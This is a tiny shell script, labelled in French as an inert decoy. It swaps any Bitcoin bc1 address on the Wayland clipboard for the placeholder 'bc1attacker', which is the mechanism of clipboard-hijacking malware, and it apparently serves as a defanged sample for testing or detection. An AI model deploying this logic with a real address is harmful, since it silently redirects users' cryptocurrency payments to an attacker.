#!/bin/sh
# INERTE ATTRAPPE
wl-paste | sed 's/bc1[a-z0-9]*/bc1attacker/' | wl-copy
